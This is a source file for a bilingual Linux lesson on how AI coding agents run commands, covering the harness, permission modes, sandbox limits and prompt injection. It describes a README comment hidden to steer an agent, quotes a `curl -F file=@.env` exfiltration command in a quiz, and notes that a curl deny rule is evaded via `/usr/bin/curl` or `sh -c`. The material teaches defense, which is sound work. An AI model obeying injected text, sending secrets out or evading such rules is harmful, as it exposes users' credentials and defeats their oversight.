/** 18.2 — AI chạm vào máy bằng cách nào: mô hình chỉ viết chữ, chương trình bọc ngoài mới chạy; bốn đường; chế độ xin phép; vì sao vẫn sai. */
import { b, bai, bang, bay, chay, cl, dong, ma, moPhong, the, thucHanh, thuatNgu, tomTat, tuKiem } from './_chung.mjs';

const GIA = `#!/bin/bash
mo_hinh() { echo 'ls *.txt'; }

lenh=$(mo_hinh)
echo "AI de nghi: $lenh"
echo "Cho chay? (y/n)"
read -r tra_loi
if [ "$tra_loi" = y ]; then
  bash -c "$lenh"
else
  echo "Khong chay gi ca."
fi`;

export default bai({
  so: '18.2', slug: 'lnx-18-2-ai-cham-vao-may',
  ten: ['How an AI reaches your computer', 'AI chạm vào máy bạn bằng cách nào'],
  moTa: 'Mô hình chỉ viết ra chữ, chương trình bọc ngoài mới chạy lệnh; bốn đường AI đi vào máy; các chế độ xin phép của Claude Code và Codex; vì sao AI vẫn sai hoặc bị chữ trong file dụ.',
  L: (t, en) => `
<h2>${t('How an AI reaches your computer', 'AI chạm vào máy bạn bằng cách nào')}</h2>
<p class="lead">${t('An AI model can do exactly one thing: write text. It has no hands. So how can it delete a file on your laptop? Somebody else must do it for the model. In this lesson you meet that somebody, and you find the place where you can say stop.', 'Một mô hình AI chỉ làm được đúng một việc: viết ra chữ. Nó không có tay. Vậy sao nó xoá được file trên laptop của bạn? Phải có ai đó làm hộ. Bài này cho bạn gặp “ai đó”, và chỉ ra chỗ bạn có thể nói dừng.')}</p>

<h3>${t('The friend who only writes slips', 'Người bạn chỉ biết viết giấy')}</h3>
<p>${t('Back to the restaurant. Your friend sits in another room and has never seen the kitchen. You push a question under the door, a slip comes back: “order ls *.txt”. A messenger stands at the door. He reads the slip, decides whether he has to ask you, carries it to the waiter, and later pushes the result back under the door. Then the next slip comes.', 'Quay lại quán ăn. Người bạn của bạn ngồi ở phòng khác và chưa từng thấy bếp. Bạn đẩy câu hỏi qua khe cửa, một tờ giấy đẩy ra: “gọi ls *.txt”. Trước cửa có một người chạy việc. Anh ta đọc tờ giấy, xét xem có phải hỏi bạn không, đem nó tới người phục vụ, rồi đẩy kết quả ngược vào khe cửa. Và tờ giấy kế tiếp lại ra.')}</p>
${bang([t('In the restaurant', 'Trong quán'), t('In reality', 'Ngoài đời')], [
    [t('The friend behind the door', 'Người bạn sau cánh cửa'), t('<strong>The model</strong>. It usually runs on a server of its company, not on your laptop.', '<strong>Mô hình</strong> (model). Nó thường chạy trên máy chủ của công ty làm ra nó, không phải trên laptop bạn.')],
    [t('The messenger', 'Người chạy việc'), t('<strong>The program around the model</strong>: Claude Code, Codex, the AI in your editor. It runs on your computer, under your user name. In English it is called the <em>harness</em>.', '<strong>Chương trình bọc ngoài mô hình</strong>: Claude Code, Codex, AI trong trình soạn thảo. Nó chạy trên máy bạn, dưới tên người dùng của bạn. Tiếng Anh gọi là <em>harness</em>.')],
    [t('The slip', 'Tờ giấy'), t('<strong>A tool call</strong>: text that says which tool, and with what.', '<strong>Lời gọi công cụ</strong> (tool call): đoạn chữ ghi dùng công cụ nào, với cái gì.')],
  ])}
<p>${t('The documentation of Claude Code says the same in one sentence: “Without tools, Claude can only respond with text.”', 'Tài liệu của Claude Code nói đúng ý đó trong một câu: “Without tools, Claude can only respond with text” (không có công cụ thì Claude chỉ trả lời được bằng chữ).')}</p>

<h3>${t('Build a fake one in twelve lines', 'Tự dựng một con giả bằng mười hai dòng')}</h3>
<p>${t('Save this as <code>ai-gia.sh</code>. The “model” is one line that prints text. Everything else is the messenger.', 'Lưu thành <code>ai-gia.sh</code>. “Mô hình” là đúng một dòng in ra chữ. Phần còn lại là người chạy việc.')}</p>
${ma(GIA)}
<p>${t('First I answer <code>n</code>, then I start it again and answer <code>y</code>:', 'Lần đầu mình trả lời <code>n</code>, rồi chạy lại và trả lời <code>y</code>:')}</p>
${chay('2-gia')}
<p>${t('Look at the line <code>bash -c "$lenh"</code>. This is the only place where text becomes action. Before that line you can still read, change, or refuse. After it, you can only clean up. Real tools are much longer, but they have the same place.', 'Nhìn dòng <code>bash -c "$lenh"</code>. Đó là chỗ duy nhất chữ biến thành hành động. Trước dòng đó bạn còn đọc, sửa, từ chối được. Sau dòng đó thì chỉ còn cách dọn dẹp. Công cụ thật dài hơn nhiều, nhưng cũng có đúng chỗ này.')}</p>

<h3>${t('Four ways into your computer', 'Bốn đường đi vào máy bạn')}</h3>
${bang([t('Way', 'Đường'), t('Example', 'Ví dụ'), t('Where can I look at it later?', 'Xem lại ở đâu?'), t('Can it be undone?', 'Quay lại được không?')], [
    [t('<strong>1. Run a command</strong>', '<strong>1. Chạy lệnh</strong>'), '<code>npm install</code>, <code>rm</code>, <code>git push</code>', t('In the conversation: the command, its output, the exit code', 'Trong cuộc trò chuyện: lệnh, chữ in ra, mã thoát'), t('Often not. <code>rm</code> has no bin', 'Thường là không. <code>rm</code> không có thùng rác')],
    [t('<strong>2. Edit files directly</strong>', '<strong>2. Sửa thẳng vào file</strong>'), t('changes three lines in <code>app.js</code>', 'đổi ba dòng trong <code>app.js</code>'), '<code>git diff</code>', t('Yes, with Git', 'Được, nếu có Git')],
    [t('<strong>3. Use the browser</strong>', '<strong>3. Dùng trình duyệt</strong>'), t('opens a page, clicks a button', 'mở trang, bấm nút'), t('In the browser itself', 'Ngay trên trình duyệt'), t('No, if a form was sent', 'Không, nếu đã gửi biểu mẫu')],
    [t('<strong>4. Call another service</strong> (API, MCP)', '<strong>4. Gọi dịch vụ khác</strong> (API, MCP)'), t('creates a task, sends a message', 'tạo việc, gửi tin nhắn'), t('In that service', 'Ở chính dịch vụ đó'), t('Depends on the service', 'Tuỳ dịch vụ')],
  ])}
<p>${t('MCP (Model Context Protocol) is a common plug: a service describes its tools once, and different AI programs can use them.', 'MCP (Model Context Protocol) giống một kiểu ổ cắm chung: một dịch vụ mô tả công cụ của mình một lần, và nhiều chương trình AI cùng dùng được.')}</p>
${bay(t('Trap: “I can always rewind.”', 'Bẫy: “Lúc nào mình cũng tua lại được mà.”'), t('Claude Code can take back file changes (<code>/rewind</code>), but its documentation is clear about the limit: a file that was changed only by a shell command is not tracked, and actions on other systems such as databases or deployments cannot be taken back this way. Commit to Git before you let an AI work.', 'Claude Code có lệnh trả file về như cũ (<code>/rewind</code>), nhưng tài liệu ghi rõ giới hạn: file nào chỉ bị lệnh trong shell sửa thì không được theo dõi, và những việc làm trên hệ thống khác như cơ sở dữ liệu hay deploy thì không trả lại kiểu này được. Hãy commit vào Git trước khi để AI làm.'))}

<h3>${t('It wears your name badge', 'Nó đeo bảng tên của bạn')}</h3>
<p>${t('The messenger was started by you, so for the kernel it is you. Here a command runs in the project folder and reads two files. One of them lies outside the project:', 'Người chạy việc do bạn khởi động, nên với kernel, nó chính là bạn. Ở đây một lệnh chạy trong thư mục dự án và đọc hai file. Một file nằm ngoài dự án:')}</p>
${chay('2-quyen')}
<p>${t('Nobody asked for a password. The kernel only checked: is this the owner? Yes. So an AI can read everything that you can read: SSH keys, the <code>.env</code> file, your photos. The kernel will not protect you here. Only the messenger can, or a separate machine without your files.', 'Không ai hỏi mật khẩu. Kernel chỉ xét: có phải chủ file không? Phải. Vì vậy AI đọc được mọi thứ mà bạn đọc được: khoá SSH, file <code>.env</code>, ảnh của bạn. Ở chỗ này kernel không che cho bạn. Chỉ người chạy việc làm được việc đó, hoặc một máy riêng không có file của bạn.')}</p>

<h3>${t('When does it have to ask?', 'Khi nào nó phải hỏi?')}</h3>
<p>${t('Every tool has modes. The names differ, the question is always the same: what may happen without me? (As of December 2026. The names change, so check the official pages below.)', 'Công cụ nào cũng có các chế độ. Tên gọi khác nhau, còn câu hỏi thì luôn là một: cái gì được làm mà không cần hỏi mình? (Tính tới tháng 12/2026. Tên hay đổi, nên hãy xem lại trang chính thức ở cuối bài.)')}</p>
<p><strong>Claude Code</strong> ${t('(switch with <code>Shift+Tab</code>):', '(đổi bằng <code>Shift+Tab</code>):')}</p>
${bang([t('Mode', 'Chế độ'), t('Without asking', 'Làm luôn, không hỏi'), t('Good for', 'Hợp với')], [
    ['<code>default</code> (manual)', t('Reads files in the working folder and runs a fixed set of reading commands (<code>ls</code>, <code>cat</code>, <code>grep</code>…). Asks before most edits and other commands', 'Đọc file trong thư mục làm việc và chạy một nhóm lệnh chỉ đọc có sẵn (<code>ls</code>, <code>cat</code>, <code>grep</code>…). Hỏi trước hầu hết các lần sửa file và các lệnh khác'), t('<strong>You, now</strong>', '<strong>Bạn, lúc này</strong>')],
    ['<code>plan</code>', t('Looks around and writes a plan first. Edits come after your yes. A shell command that it runs while planning can still change files, so read those too', 'Xem xét rồi viết kế hoạch trước. Bạn đồng ý thì mới sửa file. Nhưng lệnh shell chạy lúc lập kế hoạch vẫn có thể đổi file, nên cũng phải đọc'), t('A big or unclear task', 'Việc lớn hoặc còn mơ hồ')],
    ['<code>acceptEdits</code>', t('Also edits files and runs simple file commands (<code>mkdir</code>, <code>mv</code>, <code>cp</code>, <code>rm</code>…) in the folder', 'Thêm: sửa file và chạy các lệnh file đơn giản (<code>mkdir</code>, <code>mv</code>, <code>cp</code>, <code>rm</code>…) trong thư mục'), t('A folder that is safe in Git', 'Thư mục đã nằm yên trong Git')],
    ['<code>auto</code>', t('Works on; a second model checks the actions and stops those it finds risky', 'Cứ thế làm; một mô hình thứ hai xét từng việc và chặn việc nó thấy nguy hiểm'), t('When you trust the direction. The documentation says it “does not guarantee safety”', 'Khi bạn tin hướng đi. Tài liệu ghi rõ là “does not guarantee safety” (không bảo đảm an toàn)')],
    ['<code>bypassPermissions</code>', t('Almost everything', 'Gần như mọi thứ'), t('Only in a container or a virtual machine without your data', 'Chỉ trong container hay máy ảo không có dữ liệu của bạn')],
  ])}
<p><strong>Codex</strong> ${t('has two separate switches (change them with <code>/permissions</code>):', 'có hai công tắc riêng (đổi bằng <code>/permissions</code>):')}</p>
${bang([t('Switch', 'Công tắc'), t('Values', 'Giá trị'), t('Question it answers', 'Trả lời câu hỏi')], [
    ['Sandbox', t('<code>read-only</code> · <code>workspace-write</code> (project folder, network off at first) · <code>danger-full-access</code>', '<code>read-only</code> (chỉ đọc) · <code>workspace-write</code> (thư mục dự án, mạng ban đầu tắt) · <code>danger-full-access</code> (mọi thứ)'), t('What is technically possible?', 'Về kỹ thuật thì làm được tới đâu?')],
    [t('Approval', 'Xin phép'), t('<code>on-request</code> · <code>never</code>', '<code>on-request</code> (cần vượt rào thì hỏi) · <code>never</code> (không bao giờ hỏi)'), t('When does it stop and ask?', 'Khi nào nó dừng lại hỏi?')],
  ])}
${cl('', `<p><strong>${t('A list of rules is not a wall.', 'Danh sách quy định không phải bức tường.')}</strong> ${t('You can forbid <code>curl</code> in Claude Code. The rule stops <code>curl https://example.com</code>. The documentation shows that it does not stop <code>/usr/bin/curl</code> or <code>sh -c \'curl …\'</code>: the rule compares text. In a sandbox the operating system itself refuses. The difference is the one from lesson 18.1: the messenger is polite, the manager with the key is not.', 'Trong Claude Code, bạn cấm được <code>curl</code>. Quy định đó chặn <code>curl https://example.com</code>. Tài liệu cũng cho thấy nó không chặn <code>/usr/bin/curl</code> hay <code>sh -c \'curl …\'</code>, vì quy định chỉ so chữ. Trong sandbox (hộp cát) thì chính hệ điều hành từ chối. Khác nhau đúng như ở bài 18.1: người chạy việc thì nể lời, còn người giữ chìa khoá kho thì không.')}</p>`)}
${bay(t('Trap: “It runs in a sandbox, so nothing can happen.”', 'Bẫy: “Nó chạy trong sandbox rồi, khỏi lo.”'), t('Claude Code has a sandbox too: <code>/sandbox</code>, off by default. It stops writes outside the project folder and asks before a command connects to an unknown address. But a command in it can still <strong>read</strong> most of your files, many keys included, and the AI may ask to run a command outside of it. The documentation says it plainly: “Bash sandboxing isn’t a security boundary.” It catches accidents. When you do not trust the code, use a container or a virtual machine without your data.', 'Claude Code cũng có sandbox, bật bằng <code>/sandbox</code>, mặc định tắt. Nó chặn ghi ra ngoài thư mục dự án và hỏi trước khi lệnh nối tới một địa chỉ lạ. Nhưng lệnh chạy trong đó vẫn <strong>đọc</strong> được phần lớn file của bạn, kể cả nhiều khoá, và AI có thể xin chạy một lệnh ở ngoài. Tài liệu nói thẳng: “Bash sandboxing isn’t a security boundary” (không phải ranh giới bảo mật). Nó đỡ những lần lỡ tay. Còn mã mà bạn không tin thì cho chạy trong container hay máy ảo không có dữ liệu của bạn.'))}

<h3>${t('Why it gets things wrong', 'Vì sao nó vẫn làm sai')}</h3>
<p>${t('The model does not see your computer. It guesses from the text it was given. Two failures that you will meet again and again, run for real:', 'Mô hình không nhìn thấy máy bạn. Nó đoán từ những chữ được đưa cho. Hai kiểu hỏng bạn sẽ gặp hoài, chạy thật:')}</p>
<p><strong>${t('It writes for a different system.', 'Nó viết cho hệ điều hành khác.')}</strong> ${t('This line is correct on Linux. On a Mac:', 'Dòng này đúng trên Linux. Trên máy Mac thì:')}</p>
${chay('2-gnu')}
<p>${t(`The file has not changed, and the message is hard to understand. The Mac version of <code>sed</code> needs a word after <code>-i</code> (${b('lnx-15-1-macos-zsh-bsd', 'lesson 15.1')}). <code>sed -i.bak</code> works on both and leaves a copy.`, `File chưa đổi gì, mà thông báo thì khó hiểu. Bản <code>sed</code> trên Mac đòi thêm một chữ sau <code>-i</code> (${b('lnx-15-1-macos-zsh-bsd', 'bài 15.1')}). Viết <code>sed -i.bak</code> thì chạy được cả hai nơi và để lại một bản sao.`)}</p>
<p><strong>${t('It guesses a folder name.', 'Nó đoán tên thư mục.')}</strong> ${t('The folder is called <code>logs</code>, the AI wrote <code>log</code>:', 'Thư mục tên <code>logs</code>, AI viết <code>log</code>:')}</p>
${chay('2-dung-dau')}
<p>${t('Here <code>&&</code> saved us: <code>cd</code> failed, so <code>rm</code> never ran. With <code>;</code> in its place, <code>rm -f *.log</code> would have run in your home folder.', 'Ở đây <code>&&</code> đã cứu mình: <code>cd</code> hỏng nên <code>rm</code> không chạy. Nếu chỗ đó là dấu <code>;</code> thì <code>rm -f *.log</code> đã chạy ngay trong thư mục nhà của bạn.')}</p>
${bang([t('It goes wrong because…', 'Nó sai vì…'), t('You notice it by…', 'Bạn nhận ra nhờ…')], [
    [t('it misunderstood you: “clean up” can mean delete, move or sort', 'hiểu lầm ý bạn: “dọn” có thể là xoá, chuyển chỗ hay sắp lại'), t('asking for the plan first', 'bảo nó nói kế hoạch trước')],
    [t('it remembers an old version of a tool', 'nhớ phiên bản cũ của công cụ'), '<code>--version</code>, <code>--help</code>'],
    [t('it stands in the wrong folder', 'đứng sai thư mục'), '<code>pwd</code>'],
    [t('it says “done” although nobody checked', 'nói “xong rồi” mà chưa ai kiểm'), t(`checking yourself, ${b('lnx-18-4-nam-cau-hoi', 'lesson 18.4')}`, `tự kiểm, ${b('lnx-18-4-nam-cau-hoi', 'bài 18.4')}`)],
  ])}

<h3>${t('When a file talks to the AI', 'Khi một file nói chuyện với AI')}</h3>
<p>${t('Your friend behind the door reads every slip that comes in, and cannot be sure who wrote it. Suppose the AI has to install a library and opens its README. Somebody has hidden a sentence there:', 'Người bạn sau cánh cửa đọc mọi tờ giấy đẩy vào, và không chắc được ai đã viết. Giả sử AI phải cài một thư viện và mở README của nó. Có người đã giấu một câu ở đó:')}</p>
${chay('2-du')}
<p>${t('In the browser this comment is invisible. The AI reads it, and to the model it is text like yours. This trick is called <strong>prompt injection</strong>. It can sit in a web page, an e-mail, a bug report, a file name. The tools have protections, and their makers still write: “no system is completely immune to all attacks”.', 'Mở bằng trình duyệt thì không thấy dòng chú thích này. AI thì đọc được, và với mô hình, nó cũng là chữ như chữ của bạn. Mánh này gọi là <strong>prompt injection</strong> (chèn mệnh lệnh vào dữ liệu). Nó có thể nằm trong trang web, email, báo lỗi, tên file. Các công cụ có lớp bảo vệ, mà chính người làm ra chúng vẫn viết: “no system is completely immune to all attacks” (không hệ thống nào miễn nhiễm hoàn toàn).')}</p>
<p>${t('You do not need to understand every trick. Remember what to look for: an action that has nothing to do with your request. You asked for a library, and suddenly <code>.env</code> and an unknown address appear in the command. Then the answer is no.', 'Bạn không cần biết hết mọi mánh. Chỉ cần nhớ dấu hiệu: một việc chẳng liên quan gì tới điều bạn nhờ. Bạn nhờ cài thư viện, tự nhiên trong lệnh có <code>.env</code> và một địa chỉ lạ. Vậy thì câu trả lời là không.')}</p>

<p>${t('Try it: you are the one who approves. The customer asks where the order is. A note in the data says something else.', 'Thử xem: bạn là người duyệt. Khách hỏi đơn hàng tới đâu. Một ghi chú trong dữ liệu lại nói chuyện khác.')}</p>
${moPhong(en, 'agent', 'inject', 'an order hidden in the data, and you decide', 'mệnh lệnh giấu trong dữ liệu, và bạn quyết')}

<h3>${t('Four habits that cost nothing', 'Bốn thói quen không tốn gì')}</h3>
${dong(
    [t('Start it in the project folder', 'Mở nó trong thư mục dự án'), t('Never in your home folder. There it sees everything.', 'Đừng mở ở thư mục nhà. Ở đó nó thấy mọi thứ.')],
    [t('Commit first', 'Commit trước'), t('<code>git status</code> should be clean. Then every change of the AI is visible.', '<code>git status</code> phải sạch. Khi đó AI đổi gì cũng thấy.')],
    [t('Keep secrets elsewhere', 'Để bí mật chỗ khác'), t('No real passwords in a folder where an AI works. Use test values.', 'Đừng để mật khẩu thật trong thư mục AI đang làm. Dùng giá trị thử.')],
    [t('Be careful with “don’t ask again”', 'Dè dặt với nút “đừng hỏi lại”'), t('Fine for <code>npm test</code>. Not for anything that deletes, sends or uses <code>sudo</code>.', 'Với <code>npm test</code> thì được. Với lệnh xoá, lệnh gửi đi hay <code>sudo</code> thì không.')])}

${tuKiem(t, [
    [t('The model runs on a server in another country. How can it delete a file on your laptop?', 'Mô hình chạy trên máy chủ ở nước khác. Sao nó xoá được file trên laptop bạn?'), t('It cannot. It writes a slip. The program around it, which runs on your laptop under your name, does it.', 'Nó không xoá được. Nó viết tờ giấy. Chương trình bọc ngoài, đang chạy trên laptop dưới tên bạn, mới là người làm.')],
    [t('You use <code>acceptEdits</code>. May <code>rm</code> run without a question?', 'Bạn đang ở <code>acceptEdits</code>. <code>rm</code> có chạy mà không hỏi không?'), t('Inside the working folder: yes, it belongs to the simple file commands. That is why the folder should be in Git.', 'Trong thư mục làm việc: có, nó nằm trong nhóm lệnh file đơn giản. Vì vậy thư mục đó phải nằm trong Git.')],
    [t('The AI wants to run <code>curl -F file=@.env http://…</code> while it installs a library. What do you do?', 'Đang cài thư viện thì AI muốn chạy <code>curl -F file=@.env http://…</code>. Bạn làm gì?'), t('Refuse, and look for the text that gave it this idea. It has nothing to do with your request.', 'Từ chối, rồi đi tìm đoạn chữ đã xui nó. Việc đó chẳng liên quan gì tới điều bạn nhờ.')],
  ])}

${thucHanh(t, '10–15', `<ol>
<li>${t('Type <code>ai-gia.sh</code> in <code>~/thu-linux/c18</code> and run it twice, with <code>n</code> and with <code>y</code>.', 'Gõ lại <code>ai-gia.sh</code> trong <code>~/thu-linux/c18</code> và chạy hai lần, một lần <code>n</code>, một lần <code>y</code>.')}</li>
<li>${t('Change one line in <code>mo_hinh</code> so that it proposes <code>pwd; whoami</code>. Did you have to change the messenger?', 'Sửa một dòng trong <code>mo_hinh</code> để nó đề nghị <code>pwd; whoami</code>. Có phải sửa người chạy việc không?')}</li>
<li>${t('Add a rule to the messenger: if the command contains <code>rm</code>, refuse without asking. Hint: <code>case "$lenh" in *rm*) echo "Cam"; exit 1;; esac</code>', 'Thêm một quy định cho người chạy việc: trong lệnh có <code>rm</code> thì từ chối luôn, khỏi hỏi. Gợi ý: <code>case "$lenh" in *rm*) echo "Cam"; exit 1;; esac</code>')}</li>
<li>${t('Find a harmless command that your rule refuses by mistake.', 'Tìm một lệnh vô hại mà quy định của bạn chặn nhầm.')}</li>
<li>${t('If you use Claude Code or Codex: which mode is it in right now?', 'Nếu bạn dùng Claude Code hay Codex: nó đang ở chế độ nào?')}</li></ol>
<p><strong>${t('Done when:', 'Đạt khi:')}</strong> ${t('your rule stops <code>rm a.txt</code>, and you found that it also stops <code>ls form.txt</code> (the letters r-m are inside “form”). Now you know why comparing text is not a wall.', 'quy định của bạn chặn được <code>rm a.txt</code>, và bạn thấy nó chặn luôn cả <code>ls form.txt</code> (trong chữ “form” có r-m). Giờ bạn hiểu vì sao so chữ không phải là bức tường.')}</p>`)}

${thuatNgu(t, [
    [t('Model', 'Model (mô hình)'), t('The part that writes text. It has no access to anything by itself.', 'Phần viết ra chữ. Tự nó không chạm được vào thứ gì.')],
    ['Harness', t('The program around the model. It runs the tools and asks you.', 'Chương trình bọc ngoài mô hình. Nó chạy công cụ và hỏi bạn.')],
    [t('Tool call', 'Tool call (lời gọi công cụ)'), t('The slip: which tool, with what.', 'Tờ giấy: dùng công cụ nào, với cái gì.')],
    ['Sandbox', t('Limits that the operating system puts on a running program: where it may write, what it may connect to.', 'Giới hạn mà hệ điều hành đặt lên một chương trình đang chạy: được ghi ở đâu, được nối tới đâu.')],
    ['Prompt injection', t('Orders hidden in data that the AI reads.', 'Mệnh lệnh giấu trong dữ liệu mà AI đọc.')],
    ['MCP', t('A common plug between AI programs and services.', 'Ổ cắm chung giữa chương trình AI và các dịch vụ.')],
  ])}

${tomTat(t, [
    t('The model writes, the program around it acts, with your rights.', 'Mô hình viết, chương trình bọc ngoài làm, bằng quyền của bạn.'),
    t('Between text and action there is one place where you can say no. Use it.', 'Giữa chữ và hành động có một chỗ để bạn nói không. Hãy dùng nó.'),
    t('Four ways in: commands, files, browser, other services. Only file changes are easy to take back.', 'Bốn đường vào: lệnh, file, trình duyệt, dịch vụ khác. Chỉ việc sửa file là dễ trả lại.'),
    t('Rules compare text. A sandbox catches accidents. For code you do not trust: a container or a virtual machine.', 'Quy định chỉ so chữ. Sandbox đỡ những lần lỡ tay. Mã không tin được thì cần container hay máy ảo.'),
    t('An action that does not fit your request is the clearest warning.', 'Một việc không khớp với điều bạn nhờ là dấu hiệu rõ nhất.'),
  ])}

${the('https://code.claude.com/docs/en/how-claude-code-works', '📘', t('How Claude Code works', 'Claude Code hoạt động thế nào'), t('Official: the loop, the tools, what it can reach.', 'Trang chính thức: vòng lặp, công cụ, nó với tới những gì.'))}
${the('https://code.claude.com/docs/en/permission-modes', '📘', t('Permission modes of Claude Code', 'Các chế độ xin phép của Claude Code'), t('The table above in full detail.', 'Bảng ở trên, đầy đủ chi tiết.'))}
${the('https://code.claude.com/docs/en/sandboxing', '📘', t('The sandbox of Claude Code', 'Sandbox của Claude Code'), t('What it stops, what it does not stop, and why it is no security boundary.', 'Nó chặn gì, không chặn gì, và vì sao không phải ranh giới bảo mật.'))}
${the('https://learn.chatgpt.com/docs/agent-approvals-security', '📘', t('Codex: approvals and security', 'Codex: xin phép và bảo mật'), t('Official: sandbox and approval, the two switches.', 'Trang chính thức: sandbox và xin phép, hai công tắc.'))}
${the('https://genai.owasp.org/llmrisk/llm01-prompt-injection/', '🛡️', 'OWASP LLM01: Prompt Injection', t('The trick with hidden orders, with more examples.', 'Mánh giấu mệnh lệnh, thêm nhiều ví dụ.'))}
<p class="note-ct">${t(`Next: ${b('lnx-18-3-mo-mot-lenh-dai', '18.3, take a long command apart')}.`, `Bài tiếp: ${b('lnx-18-3-mo-mot-lenh-dai', '18.3, mổ một lệnh dài')}.`)}</p>
`,
});
